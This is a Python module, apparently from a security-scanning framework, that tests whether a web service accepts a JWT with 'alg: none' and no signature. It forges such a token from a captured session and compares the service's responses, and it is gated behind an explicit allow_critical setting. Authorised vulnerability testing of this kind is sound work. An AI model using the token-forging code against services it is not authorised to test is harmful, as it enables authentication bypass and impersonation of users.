"""JWT alg=none: does the service accept an unsigned token with a claimed subject?

Generic authentication bypass. It re-encodes the captured token's payload with
``alg: none`` and strips the signature, then reads one safe endpoint as the
original session and as the forged subject. A matching 2xx confirms the
service trusts an unsigned token. AUTHN is critical, so the capability is a
dossier unless ``allow_critical`` is explicitly set.
"""
from __future__ import annotations

import base64
import json
import time

from app.capabilities.base import (Context, ReadyRequest, Result, denied,
                                   dossier, ok, similar, text)

NAME = "jwt_alg_none"
CATEGORY = "AUTHN"
MODE = "gated"


def _b64(data: dict) -> str:
    raw = json.dumps(data, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def _payload(token: str):
    parts = str(token or "").split(".")
    if len(parts) < 2:
        return None
    try:
        raw = parts[1] + "=" * (-len(parts[1]) % 4)
        value = json.loads(base64.urlsafe_b64decode(raw.encode()))
    except (ValueError, UnicodeError):
        return None
    return value if isinstance(value, dict) else None


def run(ctx: Context) -> list[Result]:
    token = ctx.value("token") or str(ctx.setting("token") or "")
    route = ctx.route("jwt_check", (r"dashboard|profile|me|whoami|account",),
                      methods=("GET",))
    claims = _payload(token)
    if not token or not claims or not route:
        return [Result(NAME, CATEGORY, "blocked",
                       "No captured JWT and safe check route",
                       "profile.objects.token and profile.routes.jwt_check "
                       "are required")]
    now = int(time.time())
    expires = claims.get("exp")
    if isinstance(expires, (int, float)) and expires <= now:
        return [Result(
            NAME, CATEGORY, "blocked",
            "Session token is expired; refresh the session",
            f"captured JWT exp {int(expires)} is in the past (now {now}); "
            "refresh the session and rerun; the unsigned-token request was "
            "not sent",
            critical=True,
            raw={"expired": True, "exp": int(expires), "now": now})]
    subject = str(claims.get("sub") or "")
    forged = _b64({"alg": "none", "typ": "JWT"}) + "." + _b64(claims) + "."
    url = ctx.url(route)
    steps = [
        f"GET {url} with Authorization: Bearer {forged}",
        f"compare the response with the original session for subject {subject!r}",
    ]
    manual = ReadyRequest("GET", url,
                          headers={"Authorization": "Bearer " + forged})
    if not ctx.allow_critical:
        return [dossier(
            NAME, CATEGORY, ctx,
            "Unsigned-JWT acceptance is an authentication check", steps,
            "AUTHN capability withheld: set allow_critical after reviewing "
            "the captured token and safe route",
            requests=[manual],
            expected=(f"GET {route} with the unsigned token answers 200 and "
                      f"the body matches the captured session for subject "
                      f"{subject!r} (same JSON shape / subject field)."),
            false_positive=("A 2xx that is a generic error page or a login "
                            "page carries no claimed subject and is not "
                            "acceptance; a 401/403 is a negative."),
            limits=["Use the declared test account's token only; refresh the "
                    "session if it expired and do not replay this on a "
                    "shared account.",
                    "Send one request; the forger does not touch the "
                    "account, but the server may log the attempt."])]
    owner = ctx.get(url, headers=ctx.headers)
    owner_status = int(owner.get("status") or 0)
    if owner_status in (401, 403):
        return [Result(
            NAME, CATEGORY, "blocked",
            "Session token is rejected; refresh the session",
            f"preflight GET {route} with the captured session -> "
            f"{owner_status}; refresh the session and rerun; the "
            "unsigned-token request was not sent",
            url=url, status=owner_status, critical=True,
            raw={"preflight_status": owner_status})]
    if owner_status == 0:
        return [Result(
            NAME, CATEGORY, "blocked",
            "Session preflight could not reach the check route",
            f"preflight GET {route} -> transport error; the unsigned-token "
            "request was not sent",
            url=url, critical=True,
            raw={"preflight_status": 0})]
    accepted = ctx.get(url, headers={"Authorization": "Bearer " + forged})
    if denied(accepted):
        return [Result(NAME, CATEGORY, "negative",
                       "Service rejects an unsigned JWT with the same claims",
                       f"owner -> {owner.get('status')}, forged -> "
                       f"{accepted.get('status')}", url=url,
                       status=int(accepted.get("status") or 0))]
    if not ok(accepted):
        return [Result(NAME, CATEGORY, "blocked",
                       "Forged-token response is neither an object nor a denial",
                       f"forged -> {accepted.get('status')}", url=url,
                       status=int(accepted.get("status") or 0))]
    marker = subject or str(claims.get("email") or "")
    if not marker or (marker not in text(accepted) and not similar(owner, accepted, marker)):
        return [Result(NAME, CATEGORY, "blocked",
                       "Forged token answered 2xx without the claimed subject",
                       "the response does not match the original session",
                       url=url, status=int(accepted.get("status") or 0))]
    return [Result(
        NAME, CATEGORY, "confirmed",
        "Service accepts an unsigned JWT and trusts its subject",
        f"GET {route} with alg=none for subject {marker!r} -> 200 and the "
        "original session's response shape; no signature was sent",
        url=url, status=int(accepted.get("status") or 0), critical=True,
        raw={"subject": marker, "steps": steps,
             "statuses": {"owner": int(owner.get("status") or 0),
                          "forged": int(accepted.get("status") or 0)}})]


__all__ = ["run", "NAME", "CATEGORY", "MODE"]
